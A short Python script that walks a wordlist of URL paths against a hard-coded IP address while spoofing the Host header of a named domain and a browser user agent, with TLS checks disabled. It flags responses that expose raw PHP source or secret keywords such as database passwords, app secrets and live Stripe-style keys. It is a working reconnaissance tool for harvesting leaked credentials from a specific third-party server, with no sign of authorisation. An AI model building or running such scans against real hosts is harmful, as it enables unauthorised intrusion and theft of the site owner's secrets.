import sys, os, subprocess, re
HOST=sys.argv[1] if len(sys.argv)>1 else 'subsonic.com'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36'
paths=[l.strip() for l in open('/tmp/paths2.txt') if l.strip()]
sniff=re.compile(r'(DB_PASSWORD|DB_USER|DB_NAME|APP_SECRET|MAILER_DSN|sk_live|pk_live|ws_key|password|secret)',re.I)
for p in paths:
    cmd=['curl','-sk','--max-time','25','-o','/tmp/b','-D','/tmp/h','-w','%{http_code} %{size_download} %{content_type}','-H','Host: '+HOST,'-A',UA,'https://57.128.124.17'+p]
    r=subprocess.run(cmd,capture_output=True,text=True)
    out=r.stdout.strip(); ct=int(r.returncode)
    bod=open('/tmp/b','rb').read() if os.path.exists('/tmp/b') else b''
    hd=open('/tmp/h','r',errors='replace').read() if os.path.exists('/tmp/h') else ''
    cttype=''
    m=re.search(r'(?im)^content-type:\s*(.+)$',hd)
    if m: cttype=m.group(1).strip()
    prev=re.sub(r'\s+',' ',bod[:140].decode('utf-8','replace'))
    flag=''
    if bod[:200].startswith(b'<?php') or re.search(rb'<\?php',bod[:400]): flag=' [PHP-SOURCE]'
    if sniff.search(bod.decode('utf-8','replace') if len(bod)<200000 else ''): flag+=' [SECRET-KEYWORD]'
    print('R %s rc=%s %-58s ct=%-22s | %s%s'%(out,ct,p,cttype,prev,flag),flush=True)
